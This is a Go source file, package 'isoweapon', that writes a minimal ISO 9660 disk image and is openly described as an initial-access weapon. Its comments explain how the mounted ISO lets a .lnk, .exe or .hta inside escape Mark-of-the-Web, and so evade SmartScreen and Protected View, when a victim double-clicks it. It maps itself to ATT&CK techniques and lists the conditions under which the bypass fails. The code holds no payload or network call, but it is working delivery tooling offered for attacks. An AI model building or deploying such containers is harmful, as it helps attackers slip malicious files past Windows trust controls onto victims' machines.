// Package isoweapon builds a minimal ISO 9660 disk image in pure Go, used as a
// Mark-of-the-Web (MOTW) bypass container for initial access.
//
// When a victim double-clicks a downloaded .iso, Windows 8+ mounts it as a
// drive letter. Files opened FROM that mounted volume do NOT inherit the
// Zone.Identifier ADS (MOTW) that the browser stamped on the .iso itself — so
// a .lnk / .exe / .hta inside the container runs without the SmartScreen /
// Protected-View friction that the same file would trigger if downloaded
// directly. This is T1553.005 (Subvert Trust Controls: Mark-of-the-Web Bypass),
// pairing naturally with a lnkweapon .lnk (T1204.002).
//
// The writer emits a single, flat root directory (ISO 9660 primary volume, no
// Joliet, no Rock Ridge). Filenames are upper-cased to the d-character set with
// a ";1" version — enough for Windows to mount and browse. Long / mixed-case
// names (Joliet) are a documented rest-gap.
package isoweapon

import (
	"errors"
	"strings"
)

const (
	sectorSize   = 2048
	systemArea   = 16 // sectors 0..15 reserved (zero)
	lbaPVD       = 16
	lbaTerm      = 17
	lbaPathL     = 18
	lbaPathM     = 19
	lbaRootDir   = 20
	lbaFirstFile = 21
)

// Entry is one file placed in the ISO root.
type Entry struct {
	Name string // display name; sanitized to the ISO d-charset + ";1"
	Data []byte
}

// Options configures an image build.
type Options struct {
	Label   string // volume identifier (default "INITACCESS")
	Entries []Entry
}

// Techniques are the ATT&CK IDs this capability maps to.
func Techniques() []string {
	return []string{"T1553.005", "T1204.002", "T1027"}
}

// RestGaps is the honesty surface: what this does NOT do.
func RestGaps() []string {
	return []string{
		"ISO 9660 primary volume only — no Joliet/Rock Ridge, so filenames are upper-cased 8.3-ish (d-charset) with a ;1 version. Long or mixed-case names are not preserved.",
		"MOTW bypass relies on the victim MOUNTING the .iso (double-click on Win8+). If your loader/EDR blocks mounting ISO downloads (some orgs disable it via GPO / ISO mount policy) the bypass does not apply.",
		"A raw FAT/NTFS .img or a .vhd container (which some campaigns prefer) is NOT built here — only ISO 9660. Rename-to-.img does not make Windows treat it as a FAT volume.",
		"The container itself carries MOTW; only the files opened from the MOUNTED volume escape it. Autorun.inf is ignored by modern Windows (no auto-exec).",
		"The whole root directory must fit in one 2048-byte sector (~40 short entries) — large file counts are not chunked across directory extents.",
	}
}

// Generate builds the ISO image bytes.
func Generate(o Options) ([]byte, error) {
	if len(o.Entries) == 0 {
		return nil, errors.New("no files to place in the container")
	}
	label := sanitizeVol(o.Label)
	if label == "" {
		label = "INITACCESS"
	}

	// Lay out file extents starting at lbaFirstFile; each file is sector-aligned.
	type placed struct {
		id   string // ISO identifier (NAME.EXT;1)
		lba  uint32
		size uint32
		data []byte
	}
	files := make([]placed, 0, len(o.Entries))
	seen := map[string]bool{}
	lba := uint32(lbaFirstFile)
	for _, e := range o.Entries {
		if len(e.Data) == 0 {
			continue
		}
		id := sanitizeFile(e.Name, seen)
		files = append(files, placed{id: id, lba: lba, size: uint32(len(e.Data)), data: e.Data})
		lba += sectorsFor(len(e.Data))
	}
	if len(files) == 0 {
		return nil, errors.New("all entries were empty")
	}
	totalSectors := lba // one past the last file extent

	// ── Root directory extent ───────────────────────────────────────────
	root := make([]byte, 0, sectorSize)
	root = append(root, dirRecord(0x00, lbaRootDir, sectorSize, true)...) // "."
	root = append(root, dirRecord(0x01, lbaRootDir, sectorSize, true)...) // ".."
	for _, f := range files {
		rec := fileRecord(f.id, f.lba, f.size)
		if len(root)+len(rec) > sectorSize {
			return nil, errors.New("root directory exceeds one sector; too many/long entries")
		}
		root = append(root, rec...)
	}
	rootDir := padSector(root)

	// ── Path table (single root entry), L and M forms ───────────────────
	pathL := pathTableRoot(false)
	pathM := pathTableRoot(true)
	pathSize := uint32(len(pathL)) // both forms are the same length

	// ── Primary Volume Descriptor ───────────────────────────────────────
	pvd := buildPVD(label, totalSectors, pathSize)

	// ── Volume Descriptor Set Terminator ────────────────────────────────
	term := make([]byte, sectorSize)
	term[0] = 0xFF
	copy(term[1:], "CD001")
	term[6] = 0x01

	// ── Assemble the full image ─────────────────────────────────────────
	img := make([]byte, totalSectors*sectorSize)
	// system area (0..15) stays zero
	copy(img[lbaPVD*sectorSize:], pvd)
	copy(img[lbaTerm*sectorSize:], term)
	copy(img[lbaPathL*sectorSize:], padSector(pathL))
	copy(img[lbaPathM*sectorSize:], padSector(pathM))
	copy(img[lbaRootDir*sectorSize:], rootDir)
	for _, f := range files {
		copy(img[f.lba*sectorSize:], f.data)
	}
	return img, nil
}

func sectorsFor(n int) uint32 {
	return uint32((n + sectorSize - 1) / sectorSize)
}

func padSector(b []byte) []byte {
	n := (len(b) + sectorSize - 1) / sectorSize
	if n == 0 {
		n = 1
	}
	out := make([]byte, n*sectorSize)
	copy(out, b)
	return out
}

// both16 / both32 encode ISO 9660 "both-byte-order" integers.
func both16(v uint16) []byte {
	return []byte{byte(v), byte(v >> 8), byte(v >> 8), byte(v)}
}

func both32(v uint32) []byte {
	return []byte{
		byte(v), byte(v >> 8), byte(v >> 16), byte(v >> 24),
		byte(v >> 24), byte(v >> 16), byte(v >> 8), byte(v),
	}
}

func le32(v uint32) []byte { return []byte{byte(v), byte(v >> 8), byte(v >> 16), byte(v >> 24)} }
func be32(v uint32) []byte { return []byte{byte(v >> 24), byte(v >> 16), byte(v >> 8), byte(v)} }

// recDateTime is the 7-byte directory-record timestamp (fixed, benign).
func recDateTime() []byte {
	return []byte{124, 1, 1, 0, 0, 0, 0} // 2024-01-01 00:00:00, GMT+0
}

// dirRecord builds a "." / ".." style record (single-byte identifier 0x00/0x01).
func dirRecord(id byte, lba, size uint32, isDir bool) []byte {
	rec := make([]byte, 0, 34)
	rec = append(rec, 0) // length placeholder
	rec = append(rec, 0) // extended attr length
	rec = append(rec, both32(lba)...)
	rec = append(rec, both32(size)...)
	rec = append(rec, recDateTime()...)
	flags := byte(0)
	if isDir {
		flags = 0x02
	}
	rec = append(rec, flags) // file flags
	rec = append(rec, 0)     // file unit size
	rec = append(rec, 0)     // interleave gap
	rec = append(rec, both16(1)...)
	rec = append(rec, 1)  // length of file identifier
	rec = append(rec, id) // identifier (0x00 or 0x01)
	if len(rec)%2 != 0 {
		rec = append(rec, 0)
	}
	rec[0] = byte(len(rec))
	return rec
}

// fileRecord builds a directory record for a named file.
func fileRecord(id string, lba, size uint32) []byte {
	idb := []byte(id)
	rec := make([]byte, 0, 33+len(idb)+1)
	rec = append(rec, 0)
	rec = append(rec, 0)
	rec = append(rec, both32(lba)...)
	rec = append(rec, both32(size)...)
	rec = append(rec, recDateTime()...)
	rec = append(rec, 0x00) // file flags (regular file)
	rec = append(rec, 0)
	rec = append(rec, 0)
	rec = append(rec, both16(1)...)
	rec = append(rec, byte(len(idb)))
	rec = append(rec, idb...)
	if len(rec)%2 != 0 {
		rec = append(rec, 0)
	}
	rec[0] = byte(len(rec))
	return rec
}

// pathTableRoot builds the single-entry path table (root directory).
func pathTableRoot(bigEndian bool) []byte {
	pt := make([]byte, 0, 10)
	pt = append(pt, 1) // length of directory identifier (root = 1)
	pt = append(pt, 0) // extended attr length
	if bigEndian {
		pt = append(pt, be32(lbaRootDir)...)
		pt = append(pt, 0x00, 0x01) // parent dir number = 1 (BE)
	} else {
		pt = append(pt, le32(lbaRootDir)...)
		pt = append(pt, 0x01, 0x00) // parent dir number = 1 (LE)
	}
	pt = append(pt, 0x00) // directory identifier for root (single 0 byte)
	if len(pt)%2 != 0 {
		pt = append(pt, 0)
	}
	return pt
}

// buildPVD constructs the 2048-byte Primary Volume Descriptor.
func buildPVD(label string, totalSectors, pathSize uint32) []byte {
	p := make([]byte, sectorSize)
	p[0] = 0x01 // primary volume descriptor
	copy(p[1:], "CD001")
	p[6] = 0x01                        // version
	fillAChars(p[8:40], "")            // system identifier
	fillDChars(p[40:72], label)        // volume identifier
	copy(p[80:], both32(totalSectors)) // volume space size
	copy(p[120:], both16(1))           // volume set size
	copy(p[124:], both16(1))           // volume sequence number
	copy(p[128:], both16(sectorSize))  // logical block size
	copy(p[132:], both32(pathSize))    // path table size
	copy(p[140:], le32(lbaPathL))      // type-L path table location
	// p[144:148] optional type-L = 0
	copy(p[148:], be32(lbaPathM)) // type-M path table location
	// p[152:156] optional type-M = 0
	copy(p[156:], dirRecord(0x00, lbaRootDir, sectorSize, true)) // root directory record (34 bytes)
	fillDChars(p[190:318], "")                                   // volume set identifier
	fillAChars(p[318:446], "")                                   // publisher
	fillAChars(p[446:574], "")                                   // data preparer
	fillAChars(p[574:702], "")                                   // application identifier
	// copyright / abstract / bibliographic file identifiers → fill with 0x20
	for i := 702; i < 813; i++ {
		p[i] = 0x20
	}
	copy(p[813:], volDateTime())  // creation
	copy(p[830:], volDateTime())  // modification
	copy(p[847:], zeroDateTime()) // expiration (none)
	copy(p[864:], zeroDateTime()) // effective (none)
	p[881] = 0x01                 // file structure version
	return p
}

// volDateTime is the 17-byte volume timestamp "YYYYMMDDHHMMSSHH" + GMT offset.
func volDateTime() []byte {
	b := []byte("2024010100000000")
	return append(b, 0x00) // GMT offset 0
}

func zeroDateTime() []byte {
	b := make([]byte, 17)
	for i := 0; i < 16; i++ {
		b[i] = '0'
	}
	return b
}

func fillAChars(dst []byte, s string) { fillPadded(dst, sanitizeVol(s)) }
func fillDChars(dst []byte, s string) { fillPadded(dst, sanitizeVol(s)) }

func fillPadded(dst []byte, s string) {
	for i := range dst {
		dst[i] = 0x20
	}
	copy(dst, s)
}

// sanitizeVol reduces to the d-character set (A-Z 0-9 _), upper-cased.
func sanitizeVol(s string) string {
	var b strings.Builder
	for _, r := range strings.ToUpper(s) {
		switch {
		case r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '_':
			b.WriteRune(r)
		case r == ' ' || r == '-' || r == '.':
			b.WriteByte('_')
		}
	}
	return b.String()
}

// sanitizeFile maps a display name to an ISO identifier NAME.EXT;1 (upper-case
// d-charset), de-duplicating collisions.
func sanitizeFile(name string, seen map[string]bool) string {
	name = strings.TrimSpace(name)
	if name == "" {
		name = "FILE"
	}
	base, ext := name, ""
	if i := strings.LastIndex(name, "."); i > 0 {
		base, ext = name[:i], name[i+1:]
	}
	base = clampDChars(sanitizeVol(base), 8)
	ext = clampDChars(sanitizeVol(ext), 3)
	if base == "" {
		base = "FILE"
	}
	id := base
	if ext != "" {
		id = base + "." + ext
	}
	// de-dup
	cand := id
	n := 1
	for seen[cand] {
		suffix := ""
		if ext != "" {
			suffix = "." + ext
		}
		trimmed := clampDChars(base, 6)
		cand = trimmed + pad2(n) + suffix
		n++
	}
	seen[cand] = true
	return cand + ";1"
}

func clampDChars(s string, n int) string {
	if len(s) > n {
		return s[:n]
	}
	return s
}

func pad2(n int) string {
	if n < 10 {
		return "0" + string(rune('0'+n))
	}
	return string(rune('0'+(n/10))) + string(rune('0'+(n%10)))
}
